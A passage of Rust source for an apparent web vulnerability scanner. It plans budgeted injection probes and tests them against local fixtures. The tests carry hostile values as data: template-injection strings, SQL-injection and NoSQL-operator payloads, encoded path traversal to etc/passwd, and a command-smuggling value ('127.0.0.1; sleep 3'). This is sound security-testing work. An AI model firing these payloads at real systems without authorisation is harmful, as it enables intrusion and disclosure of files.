        let base_path = r.path.split('?').next().unwrap_or(&r.path);
        if let Some(qs) = r.path.split_once('?').map(|(_, q)| q) {
            let pairs: Vec<(String, String)> = qs
                .split('&')
                .filter_map(|p| p.split_once('='))
                .map(|(k, v)| {
                    (
                        k.to_string(),
                        if v.is_empty() {
                            "readyhai".into()
                        } else {
                            v.to_string()
                        },
                    )
                })
                .collect();
            for (k, v) in &pairs {
                if classify_param(k) != ParamKind::Generic
                    && seen.insert((r.path.clone(), k.clone()))
                {
                    out.push(InjectionTarget {
                        method: "GET".into(),
                        component: base_path.to_string(),
                        label: format!("GET {base_path}"),
                        role: if matches!(r.status_code, 401 | 403) {
                            acting.clone()
                        } else {
                            "anon".into()
                        },
                        secured: matches!(r.status_code, 401 | 403),
                        param_name: k.clone(),
                        sample: v.clone(),
                        base_query: pairs.clone(),
                        base_json: None,
                        source: "deterministic",
                        // A crawled URL has no path template: nothing was declared, so there is no
                        // `{slot}` to write an encoded escape into.
                        path_template: None,
                        path_values: Vec::new(),
                    });
                }
            }
        } else if seen.insert((r.path.clone(), "template".into())) {
            // Non-FP fallback SSTI check when crawl found a Query/Form endpoint without named params.
            out.push(InjectionTarget {
                method: if r.has_form { "POST" } else { "GET" }.into(),
                component: r.path.clone(),
                label: r.path.clone(),
                role: acting.clone(),
                secured: matches!(r.status_code, 401 | 403),
                param_name: "name".into(),
                sample: "readyhai".into(),
                base_query: vec![],
                base_json: None,
                source: "deterministic",
                path_template: None,
                path_values: Vec::new(),
            });
        }
    }
    if out.is_empty() {
        // Fallback for web applications without query-string links: probe the accessible entry page
        let candidate = d.routes.iter().find(|r| {
            r.source != "probe"
                && !r.catch_all
                && !r.is_spa_shell
                && !r.auth_wall
                && (has_role || !matches!(r.status_code, 401 | 403))
        });
        if let Some(r) = candidate {
            let base_path = r.path.split('?').next().unwrap_or(&r.path);
            out.push(InjectionTarget {
                method: "GET".into(),
                component: base_path.to_string(),
                label: format!("GET {base_path}"),
                role: acting,
                secured: matches!(r.status_code, 401 | 403),
                param_name: "q".into(),
                sample: "readyhai".into(),
                base_query: vec![("q".into(), "readyhai".into())],
                base_json: None,
                source: "attacks",
                path_template: None,
                path_values: Vec::new(),
            });
        }
    }
    out
}

/// Plan parameter-targeted injection cases grounded in OpenAPI schemas or discovered routes.
pub fn plan_injection_attacks(
    d: &Discovery,
    creds: &Credentials,
    depth: Depth,
) -> Vec<PlannedCase> {
    plan_injection_attacks_with_pack(d, creds, depth, &packs::load())
}

/// Same plan, with the payload pack supplied by the caller. Separate entry point so a caller that
/// already loaded (and already reported problems for) a pack does not read the operator directory
/// once per target, and so the pack reaching the planner can be tested without touching process
/// environment, which other tests read in parallel.
pub fn plan_injection_attacks_with_pack(
    d: &Discovery,
    creds: &Credentials,
    depth: Depth,
    pack: &packs::Pack,
) -> Vec<PlannedCase> {
    plan_injection_attacks_noting(d, creds, depth, pack, &mut Vec::new())
}

/// How many injection probes a run may send, and the note when that had to be corrected.
///
/// `READYHAI_INJECTION_PROBES` raises (or lowers) the per-profile default of 12 at `standard` and
/// 28 at `deep`. It exists because that default, not the packs, is what limits how much of an
/// `attack-data` pack reaches a live target. How much that is depends on the target: measured on
/// this repository's `security-deep` OpenAPI document, the plan carries 3 pack payloads at
/// `standard` and 18 at `deep` (of 22 pack probes composed there) out of 27 shipped rows, and `deep`
/// states the cut in an `injection budget:` note; `standard` fits inside its budget and says nothing.
/// Telling an operator "raise that ceiling" without giving them a way to raise it would be a
/// capability claim with no code behind it, which is the thing this campaign keeps finding.
///
/// It is a per-run budget, not a per-target one, and it does not widen *which* parameters are
/// probed -- the target count stays at the profile's 4 (`standard`) / 8 (`deep`) -- so raising it
/// deepens coverage of the parameters already chosen rather than spraying a wider target set.
pub fn injection_probes_setting(depth: Depth) -> (usize, Option<String>) {
    parse_injection_probes(
        std::env::var(INJECTION_PROBES_ENV).ok().as_deref(),
        default_injection_probes(depth),
    )
}

/// Name of the environment variable read by [`injection_probes_setting`].
pub const INJECTION_PROBES_ENV: &str = "READYHAI_INJECTION_PROBES";

/// Most probes any single run may send for injection, however the variable is set. The number still
/// rides along in the run's request budget; this only stops a typo from meaning "run forever".
pub const HARD_MAX_INJECTION_PROBES: usize = 120;

fn default_injection_probes(depth: Depth) -> usize {
    match depth {
        Depth::Quick => 0,
        Depth::Standard => 12,
        Depth::Deep => 28,
    }
}

/// Pure form of [`injection_probes_setting`]: unset or blank keeps `default`; anything that is not a
/// positive integer keeps `default` and says so; above the ceiling is clamped and says so. A run that
/// quietly used the default because a value was misread would be reporting coverage it did not have.
pub fn parse_injection_probes(v: Option<&str>, default: usize) -> (usize, Option<String>) {
    let Some(raw) = v.map(str::trim).filter(|s| !s.is_empty()) else {
        return (default, None);
    };
    match raw.replace('_', "").parse::<usize>() {
        Ok(0) | Err(_) => (
            default,
            Some(format!(
                "{INJECTION_PROBES_ENV}={raw} is not a positive integer: using the default {default}"
            )),
        ),
        Ok(n) if n > HARD_MAX_INJECTION_PROBES => (
            HARD_MAX_INJECTION_PROBES,
            Some(format!(
                "{INJECTION_PROBES_ENV}={raw} is above the ceiling: using {HARD_MAX_INJECTION_PROBES}"
            )),
        ),
        Ok(n) => (n, None),
    }
}

/// Same plan, reporting what this per-run budget cost.
///
/// The profile composes every probe it can for its targets and keeps the first
/// [`injection_probes_setting`] of them. That single number is what limits how much of a payload pack
/// an engagement can reach, so when it bites the run has to say so: a cut nobody mentions is
/// indistinguishable from coverage that was never there, which is the defect class this whole
/// payload-as-data effort exists to remove. `notes` is only written when something was actually
/// dropped, and at most once.
pub fn plan_injection_attacks_noting(
    d: &Discovery,
    creds: &Credentials,
    depth: Depth,
    pack: &packs::Pack,
    notes: &mut Vec<String>,
) -> Vec<PlannedCase> {
    let (max_ops, max_crawl) = match depth {
        Depth::Quick => return Vec::new(),
        Depth::Standard => (4, 1),
        Depth::Deep => (8, 3),
    };
    let (max_cases, corrected) = injection_probes_setting(depth);
    if let Some(note) = corrected {
        notes.push(note);
    }
    if max_cases == 0 {
        return Vec::new();
    }
    let targets = match &d.spec {
        Some(spec) => spec_targets(spec, &d.ids, creds, max_ops),
        None => crawl_targets(d, creds, max_crawl),
    };

    // Cases are collected per target and then interleaved, target by target, rather than appended
    // target after target. With payload packs each target now composes ~10 cases instead of ~3, so
    // a target-major order plus `max_cases` let the *first* target spend the whole budget and left
    // later targets with nothing at all: adding payloads to parameters already being tested silently
    // removed a parameter from the test set. Measured, not theorised -- with packs on, the route
    // carrying this benchmark's blind boolean SQLi emitted zero probes and the finding disappeared,
    // while the report still read as a full injection pass. Round-robin guarantees every target is
    // represented, and because built-in probes precede pack rows inside a target's group, added
    // breadth costs slots only from other targets' *extra* payloads, never from proven detection.
    let mut groups: Vec<Vec<PlannedCase>> = targets
        .iter()
        .map(|t| {
            let mut one = Vec::new();
            emit_probes_for_target(t, depth, pack, &mut one);
            one
        })
        .collect();
    let mut out: Vec<PlannedCase> = Vec::new();
    // Indices of targets that still have a case to give; a target leaves the list when drained, so
    // the remaining ones keep their round-robin share instead of yielding slots to an empty one.
    let mut active: Vec<usize> = (0..groups.len())
        .filter(|i| !groups[*i].is_empty())
        .collect();
    let mut turn = 0usize;
    while out.len() < max_cases && !active.is_empty() {
        let gi = active[turn % active.len()];
        out.push(groups[gi].remove(0));
        if groups[gi].is_empty() {
            active.remove(turn % active.len());
        } else {
            turn += 1;
        }
    }
    // Anything still in a group is a probe this run will not send. Say what it was.
    let cut: Vec<&PlannedCase> = groups.iter().flat_map(|g| g.iter()).collect();
    if !cut.is_empty() && !notes.iter().any(|n| n.starts_with("injection budget:")) {
        // Name which part of the cut was unvalidated breadth. Inside a target's group the built-in
        // probes come first, so a budget cut does *not* only spend pack rows: a probe of a class
        // this build just shipped can be dropped here too, and a reader told only about pack rows
        // would conclude the shipped probes all ran.
        let mut breadth: std::collections::BTreeMap<&'static str, usize> = Default::default();
        for c in &cut {
            if let Some(kind) = crate::agent::types::planning::unvalidated_breadth(c) {
                *breadth.entry(kind).or_default() += 1;
            }
        }
        let part = if breadth.is_empty() {
            String::new()
        } else {
            let items: Vec<String> = breadth
                .iter()
                .map(|(kind, n)| match *kind {
                    k if k == crate::agent::types::planning::PACK_BREADTH => {
                        format!("{n} from the attack-data payload pack")
                    }
                    k => format!("{n} {k}"),
                })
                .collect();
            format!(" ({})", items.join(", "))
        };
        notes.push(format!(
            "injection budget: this run probes {max_ops} parameter target(s) and sends {max_cases} \
             injection probe(s) per run; {cut_total}{part} were composed and dropped, so they were \
             not sent and are not covered ({INJECTION_PROBES_ENV} raises the per-run probe count, \
             ceiling {HARD_MAX_INJECTION_PROBES})",
            cut_total = cut.len(),
        ));
    }
    out
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::agent::budget::RunBudget;
    use crate::agent::discover::{Discovery, SpecDoc};
    use crate::agent::exec::{Credentials, ExecOptions, execute_cases_gated};
    use crate::agent::oracle::Verdict;
    use crate::agent::types::ProbeOracle;
    use crate::qa::plan::Op;
    use axum::extract::Query;
    use axum::http::{HeaderValue, StatusCode, header};
    use axum::response::IntoResponse;
    use axum::routing::{get, post};
    use axum::{Json, Router};
    use serde_json::json;
    use std::collections::HashMap;
    use tokio::net::TcpListener;

    /// A JSON-body target used to get every payload as a JSON *string*, so an operator document
    /// arrived quoted -- `{"user":"{\"$ne\":null}"}` -- which is a comparison against literal text,
    /// not a predicate. The probe then reported the parameter as tested and clean. Two requests that
    /// differ only in a pair of quotes must not produce the same answer, so the builder now inserts
    /// a payload that is itself a document/array as that document.
    #[test]
    fn a_json_document_payload_reaches_a_json_body_as_a_document() {
        let base: Map<String, Value> =
            serde_json::from_str(r#"{"user":"readyhai-alice","role":"user"}"#).unwrap();

        let wire = build_json_payload(&base, "user", r#"{"$ne":null}"#);
        let sent: Value = serde_json::from_str(&wire).expect("still valid JSON");
        assert_eq!(
            sent["user"],
            serde_json::from_str::<Value>(r#"{"$ne":null}"#).unwrap(),
            "an operator document must arrive as a document; the wire was {wire}"
        );
        // The untouched fields must survive: a payload that deletes the rest of the body tests a
        // different request than the one the case claims to have sent.
        assert_eq!(sent["role"], Value::String("user".into()));
        assert!(
            !wire.contains("\\$ne"),
            "the operator must not be escaped into a string: {wire}"
        );
    }

    /// The other half of the rule, and the dangerous half: `{{1337*79}}` and `[[1337*79]]` *start*
    /// with a bracket but are template syntax, and a scalar-looking payload must not be turned into
    /// a JSON number or boolean. Reinterpreting either would send a probe that no longer tests the
    /// thing its own title claims. Checked over the payload set the binary actually ships.
    #[test]
    fn payloads_that_are_not_json_documents_are_placed_verbatim_as_strings() {
        let base: Map<String, Value> = serde_json::from_str(r#"{"name":"readyhai"}"#).unwrap();
        let mut not_documents: Vec<String> = vec![
            "{{1337*79}}".into(),
            "[[1337*79]]".into(),
            "${1337*79}".into(),
            "<%= 1337*79 %>".into(),
            "1' OR '1'='1".into(),
            "..%252f..%252fetc%252fpasswd".into(),
            "127.0.0.1; sleep 3".into(),
            // Scalar-shaped payloads: valid JSON, but not documents, so they must stay text. A `1`
            // that becomes a JSON number is a different request from the string "1".
            "1".into(),
            "true".into(),
            "null".into(),
        ];
        // Every shipped pack row, with its sample substituted: the invariant is about the payload
        // set the binary carries, not about a list someone remembered to update.
        let pack = packs::load();
        assert!(
            !pack.rows.is_empty(),
            "the pack must be embedded for this to check anything"
        );
        let mut rows_with_sample = 0usize;
        for row in &pack.rows {
            not_documents.push(row.payload.clone());
            let substituted = row.payload.replace("{sample}", "readyhai");
            if substituted != row.payload {
                rows_with_sample += 1;
            }
            not_documents.push(substituted);
        }
        assert!(
            rows_with_sample > 0,
            "the pack sample rows must be in the checked set"
        );
        let mut reinterpreted = Vec::new();
        for pl in &not_documents {
            let is_document = serde_json::from_str::<Value>(pl.trim())
                .map(|v| v.is_object() || v.is_array())
                .unwrap_or(false);
            if is_document {
                continue;
            }
            let wire = build_json_payload(&base, "name", pl);
            let sent: Value = serde_json::from_str(&wire).expect("body must stay valid JSON");
            if sent["name"] != Value::String(pl.clone()) {
                reinterpreted.push(format!("{pl:?} -> {}", sent["name"]));
            }
        }
        assert!(
            reinterpreted.is_empty(),
            "payloads that are not JSON documents were changed on the wire: {reinterpreted:?}"
        );
    }

    /// What actually goes on the wire, measured rather than assumed. `builder::body_and_type` picks
    /// the content type from the payload's *first character*, so `{{1337*79}}` is already typed as
    /// `application/json` today even though it is not valid JSON -- which means a template probe on a
    /// body parameter reaches the target as an unparseable body, not as a template string. This
    /// documents that behaviour instead of repeating my first guess about it, so the next person
    /// reading the JSON path finds the measurement. The document rule added here depends on the same
    /// first-character contract: a payload the builder inserts as a document always starts with `{`
    /// or `[`, so it is JSON-typed too. The mismatch for non-JSON brace-leading payloads is a separate
    /// defect with its own measured scope (`braced_payloads_on_a_body_target_are_json_typed_but_are_not_json`).
    #[test]
    fn a_document_payload_is_json_typed_on_the_wire() {
        let (ct, body) = crate::agent::exec::body_and_type(r#"{"$ne":null}"#);
        assert_eq!(ct, "application/json");
        assert!(body.contains("$ne"), "{body}");
        // The shipped template payload: JSON-typed, and deliberately not fixed here.
        let (ct, _) = crate::agent::exec::body_and_type("{{1337*79}}");
        assert_eq!(
            ct, "application/json",
            "measured: a leading brace infers JSON; if this changes, re-check every braced payload"
        );
    }

    /// Wire-level invariant, checked on a real plan rather than on payload strings in isolation:
    /// every case the injection planner builds for a *body* target must produce a request whose
    /// JSON-typed body the target can actually parse. A body typed `application/json` that does not
    /// parse is a request the target rejects as malformed, and the run would then report an injection
    /// probe that came back clean when what it tested was the target's JSON parser. This is the check
    /// that the document-insertion rule above cannot break: if a payload inserted as a document ever
    /// produced an unparseable body, this fails.
    #[tokio::test]
    async fn every_planned_body_case_sends_a_parseable_json_body() {
        // A spec with a string property whose name the classifier picks, so a body target exists,
        // plus a query parameter so the non-body path is exercised too.
        let spec = r#"{"openapi":"3.0.0","info":{"title":"t","version":"1"},"paths":{"/api/search":{"post":{"requestBody":{"content":{"application/json":{"schema":{"type":"object","properties":{"query":{"type":"string"},"name":{"type":"string"},"url":{"type":"string"}}}}}},"responses":{"200":{"description":"ok"}}}},"/api/items":{"get":{"parameters":[{"name":"search","in":"query","schema":{"type":"string"}}],"responses":{"200":{"description":"ok"}}}}}}"#;
        let mut notes = Vec::new();
        let doc = crate::agent::discover::spec_from_text(
            spec,
            "openapi.json".into(),
            "127.0.0.1:9411",
            &mut notes,
            true,
        )
        .expect("spec parses");
        let disc = Discovery {
            spec: Some(doc),
            ..Default::default()
        };
        let creds = crate::agent::exec::Credentials::none().with("alice", "tok");
        let pack = packs::load();
        let cases = plan_injection_attacks_noting(&disc, &creds, Depth::Deep, &pack, &mut notes);
        let mut bodies = 0usize;
        let mut unparseable = Vec::new();
        let mut document_bodies = 0usize;
        for c in &cases {
            let req = match crate::agent::exec::build_request(c, "http://127.0.0.1:9411") {
                Ok(r) => r,
                Err(e) => {
                    unparseable.push(format!("{}: request build failed: {e}", c.title));
                    continue;
                }
            };
            let Some((ct, body)) = req.body.as_ref() else {
                continue;
            };
            if !ct.starts_with("application/json") {
                continue;
            }
            bodies += 1;
            match serde_json::from_str::<Value>(body) {
                Ok(v) => {
                    // Count bodies where a probe arrived as an actual document rather than a
                    // quoted string: this is the number the document-insertion rule exists to make
                    // non-zero, and it must never be paid for by an unparseable body above.
                    if ["query", "url", "name"]
                        .iter()
                        .any(|k| v.get(*k).is_some_and(Value::is_object))
                    {
                        document_bodies += 1;
                    }
                }
                Err(e) => unparseable.push(format!("{}: {e} :: {}", c.title, body)),
            }
        }
        assert!(
            bodies > 0,
            "no JSON bodies were planned, so this checked nothing; notes {notes:?}"
        );
        assert!(
            unparseable.is_empty(),
            "{} JSON-typed body/bodies could not be parsed ({document_bodies} of {bodies} arrived as              documents): {unparseable:?}",
            unparseable.len()
        );
    }

    /// One GET operation with the given path parameters, parsed the way a real run parses a
    /// fetched document, so the plan under test goes through the same spec model.
    fn path_param_spec(path: &str, params: serde_json::Value) -> SpecDoc {
        let doc = json!({
            "openapi": "3.0.3",
            "info": {"title": "t", "version": "1"},
            "paths": {
                path: {
                    "get": {
                        "parameters": params,
                        "responses": {"200": {"description": "ok"}}
                    }
                }
            }
        });
        crate::agent::discover::spec_from_text(
            &doc.to_string(),
            "openapi.json".into(),
            "127.0.0.1:9411",
            &mut Vec::new(),
            true,
        )
        .expect("spec parses")
    }

    #[test]
    fn a_file_path_parameter_declared_in_path_is_probed_in_the_request_target() {
        let spec = path_param_spec(
            "/public/plugins/{pluginId}/{file}",
            json!([
                {"name": "pluginId", "in": "path", "required": true,
                 "schema": {"type": "string", "enum": ["alertlist", "text"]}},
                {"name": "file", "in": "path", "required": true,
                 "schema": {"type": "string", "example": "plugin.json"}}
            ]),
        );
        let targets = spec_targets(&spec, &Default::default(), &Credentials::none(), 4);
        let t = targets
            .iter()
            .find(|t| t.param_name == "file")
            .expect("the file-shaped path parameter becomes a target");
        assert_eq!(
            t.path_template.as_deref(),
            Some("/public/plugins/{pluginId}/{file}")
        );
        // The other slot is filled from ITS declared schema, not guessed.
        assert_eq!(
            t.path_values,
            vec![("pluginId".to_string(), "alertlist".to_string())]
        );

        let cases = plan_injection_attacks_noting(
            &Discovery {
                spec: Some(spec),
                ..Default::default()
            },
            &Credentials::none(),
            Depth::Standard,
            &packs::load(),
            &mut vec![],
        );
        let path_cases: Vec<&PlannedCase> = cases
            .iter()
            .filter(|c| c.component.contains("etc%2fpasswd") || c.component.contains("etc%252f"))
            .collect();
        assert_eq!(
            path_cases
                .iter()
                .map(|c| c.component.as_str())
                .collect::<Vec<_>>(),
            vec![
                // the advisory's own encoding, in the request target, with the plugin slot
                // resolved, and climbed deep enough to leave the plugin dir on the real product
                "/public/plugins/alertlist/..%2f..%2f..%2f..%2f..%2f..%2f..%2f..%2f..%2f..%2f..%2f..%2fetc%2fpasswd",
                "/public/plugins/alertlist/..%252f..%252f..%252f..%252f..%252f..%252f..%252f..%252f..%252f..%252f..%252f..%252fetc%252fpasswd",
            ],
            "{:?}",
            cases.iter().map(|c| &c.component).collect::<Vec<_>>()
        );
        for c in &path_cases {
            // Nothing rides the query string or a body here: those are the channels this probe
            // exists to avoid.
            assert_eq!(c.payload, None, "{}", c.title);
            assert!(!c.component.contains('?'), "{}", c.component);
            assert_eq!(c.source.as_deref(), Some(NEW_CLASS_CASE_SOURCE));
        }
    }

    /// "Additive", pinned. The reason this class was only ever graded through query shapes is that
    /// the planner had one channel; adding the second must not take the first away, or the pair of
    /// eval expectations for `cve-2021-43798` would trade one finding for the other instead of
    /// doubling the surfaces tested.
    #[test]
    fn the_query_shaped_traversal_probe_survives_the_new_path_channel() {
        let spec = path_param_spec(
            "/public/plugins/{pluginId}/{file}",
            json!([
                {"name": "pluginId", "in": "path", "required": true,
                 "schema": {"type": "string", "enum": ["alertlist"]}},
                {"name": "file", "in": "path", "required": true,
                 "schema": {"type": "string", "example": "plugin.json"}}
            ]),
        );
        // Same file name twice: once as a path segment, once as a query pair.
        let mut v = spec.doc.clone();
        v["paths"]["/"] = json!({
            "get": {"parameters": [{"name": "file", "in": "query",
                                    "schema": {"type": "string"}}],
                    "responses": {"200": {"description": "ok"}}}
        });
        let doc = crate::agent::discover::spec_from_text(
            &v.to_string(),
            "openapi.json".into(),
            "127.0.0.1:9411",
            &mut Vec::new(),
            true,
        )
        .expect("spec parses");
        let cases = plan_injection_attacks_noting(
            &Discovery {
                spec: Some(doc),
                ..Default::default()
            },
            &Credentials::none(),
            Depth::Standard,
            &packs::load(),
            &mut Vec::new(),
        );
        let query_shaped = cases.iter().any(|c| {
            c.component == "/" && c.payload.as_deref().is_some_and(|p| p.contains("..%252f"))
        });
        let path_shaped = cases
            .iter()
            .any(|c| c.payload.is_none() && c.component.starts_with("/public/plugins/"));
        assert!(
            query_shaped && path_shaped,
            "query={query_shaped} path={path_shaped}: {:?}",
            cases
                .iter()
                .map(|c| (c.method.clone(), c.component.clone(), c.payload.clone()))
                .collect::<Vec<_>>()
        );
    }

    #[test]
    fn a_path_parameter_that_is_not_file_shaped_gets_no_traversal_target() {
        // `{id}` is an object reference, tested by the authz/BOLA classes. Spraying it with
        // traversal would spend probe budget spraying a record id.
        let spec = path_param_spec(
            "/orders/{id}",
            json!([{"name": "id", "in": "path", "required": true,
                    "schema": {"type": "integer", "minimum": 1}}]),
        );
        let targets = spec_targets(&spec, &Default::default(), &Credentials::none(), 4);
        assert!(
            targets.iter().all(|t| t.path_template.is_none()),
            "{:?}",
            targets.iter().map(|t| &t.param_name).collect::<Vec<_>>()
        );
    }

    /// The guard's other side: a template this build cannot fill completely is a route it does not
    /// test, rather than a half-filled URL sent as evidence.
    #[test]
    fn an_unfillable_path_template_yields_no_case_rather_than_a_broken_request() {
        let v = &[("pluginId".to_string(), "a".to_string())];
        assert_eq!(
            fill_path_template("/x/{other}/{file}", v, "file", "..%2f").as_deref(),
            None,
            "no value for {{other}}"
        );
        assert_eq!(
            fill_path_template("/x/{file}", &[], "file", "a b").as_deref(),
            None,
            "a whitespace-bearing target would be refused by `normalize_component` anyway"
        );
        assert_eq!(
            fill_path_template("/x/{file}", &[], "file", "a{b").as_deref(),
            None
        );
        assert_eq!(
            fill_path_template("/x/{file}", &[], "file", "..%2f").as_deref(),
            Some("/x/..%2f"),
            "the vector reaches the path with its encoding untouched"
        );
    }

    #[test]
    fn parameter_classifier_maps_semantics_accurately() {
        assert_eq!(classify_param("redirect_uri"), ParamKind::Redirect);
        assert_eq!(classify_param("next"), ParamKind::Redirect);
        assert_eq!(classify_param("webhook_url"), ParamKind::UrlLike);
        assert_eq!(classify_param("avatar_url"), ParamKind::UrlLike);
        assert_eq!(classify_param("filename"), ParamKind::FilePath);
        assert_eq!(classify_param("template"), ParamKind::TemplateOrText);
        assert_eq!(classify_param("greeting"), ParamKind::TemplateOrText);
        assert_eq!(classify_param("order_by"), ParamKind::SqlOrLookup);
        assert_eq!(classify_param("target_host"), ParamKind::CmdExec);
        assert_eq!(classify_param("page_size"), ParamKind::Generic);
    }

    #[test]
    fn plans_and_executes_targeted_ssrf_open_redirect_ssti_and_boolean_sqli() {
        let rt = tokio::runtime::Runtime::new().unwrap();
        let url = rt.block_on(async {
            let client = reqwest::Client::new();
            let app = Router::new()
                .route(
                    "/go",
                    get(|Query(q): Query<HashMap<String, String>>| async move {
                        if let Some(next) = q.get("next") {
                            let mut resp = StatusCode::FOUND.into_response();
                            if let Ok(hv) = HeaderValue::from_str(next) {
                                resp.headers_mut().insert(header::LOCATION, hv);
                            }
                            return resp;
                        }
                        StatusCode::OK.into_response()
                    }),
                )
                .route(
                    "/fetch",
                    post(move |Json(v): Json<serde_json::Value>| {
                        let client = client.clone();
                        async move {
                            if let Some(u) = v.get("webhook_url").and_then(|s| s.as_str()) {
                                let _ = client.get(u).send().await;
                            }
                            (StatusCode::OK, Json(json!({"queued": true})))
                        }
                    }),
                )
                .route(
                    "/render",
                    get(|Query(q): Query<HashMap<String, String>>| async move {
                        let name = q.get("name").map(String::as_str).unwrap_or("world");
                        let rendered = if name.contains("{{1337*79}}") {
                            "Hello 105623".to_string()
                        } else {
                            format!("Hello {name}")
                        };
                        (StatusCode::OK, rendered)
                    }),
                )
                .route(
                    "/items",
                    get(|Query(q): Query<HashMap<String, String>>| async move {
                        let s = q.get("search").map(String::as_str).unwrap_or("");
                        if s.contains("'1'='2") {
                            (StatusCode::OK, Json(json!({"items": []})))
                        } else {
                            (
                                StatusCode::OK,
                                Json(json!({"items": [{"id": 1, "title": "Widget Alpha"}, {"id": 2, "title": "Widget Beta"}]})),
                            )
                        }
                    }),
                )
                .route(
                    "/clean",
                    get(|Query(q): Query<HashMap<String, String>>| async move {
                        let _ = q;
                        (StatusCode::OK, Json(json!({"items": []})))
                    }),
                );
            let listener = TcpListener::bind("127.0.0.1:0").await.unwrap();
            let addr = listener.local_addr().unwrap();
            tokio::spawn(async move {
                axum::serve(listener, app).await.unwrap();
            });
            format!("http://{addr}")
        });

        let openapi = json!({
            "openapi": "3.0.3",
            "info": {"title": "Test", "version": "1"},
            "paths": {
                "/go": {
                    "get": {
                        "parameters": [{"name": "next", "in": "query", "schema": {"type": "string"}}]
                    }
                },
                "/fetch": {
                    "post": {
                        "requestBody": {
                            "required": true,
                            "content": {"application/json": {"schema": {
                                "type": "object",
                                "required": ["webhook_url"],
                                "properties": {"webhook_url": {"type": "string"}}
                            }}}
                        },
                        "responses": {"200": {"description": "ok"}}
                    }
                },
                "/render": {
                    "get": {
                        "parameters": [{"name": "name", "in": "query", "schema": {"type": "string"}}]
                    }
                },
                "/items": {
                    "get": {
                        "parameters": [{"name": "search", "in": "query", "schema": {"type": "string"}}]
                    }
                },
                "/clean": {
                    "get": {
                        "parameters": [{"name": "search", "in": "query", "schema": {"type": "string"}}]
                    }
                }
            }
        });
        let doc = SpecDoc {
            base_path: "".into(),
            source: "openapi.json".into(),
            doc: openapi,
            ops: vec![
                Op {
                    method: "GET".into(),
                    path: "/go".into(),
                    operation_id: None,
                    secured: false,
                    has_body: false,
                },
                Op {
                    method: "POST".into(),
                    path: "/fetch".into(),
                    operation_id: None,
                    secured: false,
                    has_body: true,
                },
                Op {
                    method: "GET".into(),
                    path: "/render".into(),
                    operation_id: None,
                    secured: false,
                    has_body: false,
                },
                Op {
                    method: "GET".into(),
                    path: "/items".into(),
                    operation_id: None,
                    secured: false,
                    has_body: false,
                },
                Op {
                    method: "GET".into(),
                    path: "/clean".into(),
                    operation_id: None,
                    secured: false,
                    has_body: false,
                },
            ],
        };
        let mut d = Discovery::default();
        d.spec = Some(doc);
        let creds = Credentials::none();

        assert!(plan_injection_attacks(&d, &creds, Depth::Quick).is_empty());

        let mut cases = plan_injection_attacks(&d, &creds, Depth::Deep);
        assert!(cases.iter().any(|c| matches!(
            c.probe_oracle,
            Some(ProbeOracle::OpenRedirect { .. })
        ) && c.component == "/go"));
        assert!(cases.iter().any(|c| matches!(
            c.probe_oracle,
            Some(ProbeOracle::OastCallback { .. })
        ) && c.component == "/fetch"));
        assert!(
            cases
                .iter()
                .any(|c| matches!(c.probe_oracle, Some(ProbeOracle::Ssti { .. }))
                    && c.component == "/render")
        );
        assert!(cases.iter().any(|c| matches!(
            c.probe_oracle,
            Some(ProbeOracle::BooleanDiff { .. })
        ) && c.component == "/items"));

        for (i, c) in cases.iter_mut().enumerate() {
            c.id = format!("INJ-{:03}", i + 1);
        }
        let mut budget = RunBudget::new(200, 200, std::time::Duration::from_secs(30), 50.0);
        let results = execute_cases_gated(&cases, &url, &ExecOptions::default(), &mut budget, None);

        assert!(
            results
                .iter()
                .any(|r| r.status == "FAIL" && r.component.starts_with("/go")),
            "expected open redirect fail: {results:?}"
        );
        assert!(
            results
                .iter()
                .any(|r| r.status == "FAIL" && r.component == "/fetch"),
            "expected SSRF OAST fail: {results:?}"
        );
        assert!(
            results
                .iter()
                .any(|r| r.status == "FAIL" && r.component.starts_with("/render")),
            "expected SSTI fail: {results:?}"
        );
        assert!(
            results
                .iter()
                .any(|r| r.status == "FAIL" && r.component.starts_with("/items")),
            "expected blind boolean SQLi fail: {results:?}"
        );
        assert!(
            !results
                .iter()
                .any(|r| r.status == "FAIL" && r.component.starts_with("/clean")),
            "clean route must never fail: {results:?}"
        );
    }

    /// What a lookup endpoint does with `filter[$ne]=v` decides everything, so the three fixtures
    /// below differ *only* in that one decision:
    ///
    /// - `/unsafe` nests bracket keys (Express 4's default `qs` setting) and feeds the result to a
    ///   Mongo-style matcher, so the operator changes which documents come back. Real injection.
    /// - `/cast` refuses to coerce an operator on a typed field and answers HTTP 500 with a
    ///   `CastError`, which is exactly what Mongoose does. Nothing is injectable, and before the
    ///   judge gate the 500 on one side of the pair was itself reported as a Critical finding.
    /// - `/clean` ignores unknown parameter names entirely and must never fail.
    ///
    /// Each route also records the raw query string it received. That is what stops this test from
    /// passing vacuously: if the payload were ever demoted to `?q=filter%5B...%5D...` (the
    /// `form_key_re` bug this change fixes) the handlers would see nothing, `/unsafe` would return
    /// the same rows for both halves, and the assertion below would fail instead of quietly agreeing.
    #[test]
    fn nosql_operator_differential_finds_an_unsafe_lookup_and_spares_the_safe_ones() {
        use std::sync::{Arc, Mutex};
        #[derive(Clone, Default)]
        struct Seen(Arc<Mutex<Vec<String>>>);

        /// Apply the decoded `filter` predicate to a fixed document set. axum percent-decodes the
        /// pairs, so the key here is literally `filter[$ne]` -- the same key Express 4's `qs` gives a
        /// handler, which is the whole property the fixture is meant to model.
        /// `typed` models Mongoose refusing to cast an operator onto a typed field.
        fn eval_filter(pairs: &[(String, String)], typed: bool) -> Result<Vec<&'static str>, ()> {
            const DOCS: [&str; 3] = ["widget-alpha", "widget-beta", "widget-gamma"];
            let mut rows = DOCS.to_vec();
            for (key, value) in pairs {
                let Some(op) = key
                    .strip_prefix("filter[$")
                    .and_then(|t| t.strip_suffix(']'))
                else {
                    continue; // a plain `filter=value` is a search term, not an operator
                };
                if typed {
                    return Err(()); // CastError, surfaced by the app as a 500
                }
                rows.retain(|doc| match op {
                    "eq" => *doc == value.as_str(),
                    "ne" => *doc != value.as_str(),
                    "gt" => *doc > value.as_str(),
                    "lt" => *doc < value.as_str(),
                    // An operator the driver does not know is an error, not an empty result set.
                    _ => true,
                });
            }
            Ok(rows)
        }

        // `blocked_ops` models a WAF/mod_security rule list that keys on individual operator
        // tokens (real rules ship `\$eq`, `\$regex`, `\$where` patterns and not their neighbours).
        // It is matched against the **raw** query string because that is what a WAF sees, before
        // any decoding. The point of the route: such a rule fires on one half of a differential
        // pair and not the other, which is precisely the asymmetry that makes an un-gated judge
        // report a Critical injection finding out of a 403.
        let route = |seen: Seen,
                     typed: bool,
                     ignores_operators: bool,
